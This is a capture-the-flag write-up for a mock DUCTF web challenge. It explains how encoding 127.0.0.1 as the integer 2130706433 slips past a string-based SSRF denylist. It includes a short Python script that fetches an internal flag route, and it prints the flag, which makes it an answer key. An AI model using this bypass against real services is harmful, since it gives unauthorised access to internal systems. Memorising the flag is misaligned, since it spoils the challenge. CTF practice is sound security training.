---
title: "Any Map You Point It At"
ctf: "DUCTF 2026 Mock"
date: 2026-10-22
category: web
difficulty: medium
points: 500
flag_format: "DUCTF{...}"
author: "ductf"
---

# Any Map You Point It At

## Summary

The kiosk is an SSRF proxy that blocks a few hostname strings before fetching a
user-supplied URL. Its blocklist does not canonicalize IPv4 addresses, so the
integer form of loopback bypasses validation and reaches the internal
cartographer at `127.0.0.1:8081`.

## Solution

### Step 1: Identify the internal service

The main page submits a `url` form parameter to `POST /fetch`. Its HTML comment
states that the cartographer is available only at `127.0.0.1:8081`.

A direct request is rejected:

```text
http://127.0.0.1:8081/  ->  403 the kiosk will not reach '127.0.0.1'
```

The decimal integer `2130706433` represents the same IPv4 address
(`0x7f000001`, or `127.0.0.1`), but it is a different hostname string. It
therefore passes the string-based denylist and resolves to loopback when the
kiosk fetches it.

### Step 2: Request the internal flag route

Fetching the cartographer index through the kiosk reveals `/control/flag`.
The following complete script reads that route and prints the result:

```python
import requests

BASE = "https://metrossrf-a984fb864d20.inst.mock.ductf.com"
internal_url = "http://2130706433:8081/control/flag"

response = requests.post(f"{BASE}/fetch", data={"url": internal_url}, timeout=15)
response.raise_for_status()
print(response.text.strip())
```

Output:

```text
DUCTF{tHe_5tatioN_ki05K_wa1ked_str41ght_1N7o_i7s_0Wn_looPB4Ck}
```

## Flag

```text
DUCTF{tHe_5tatioN_ki05K_wa1ked_str41ght_1N7o_i7s_0Wn_looPB4Ck}
```
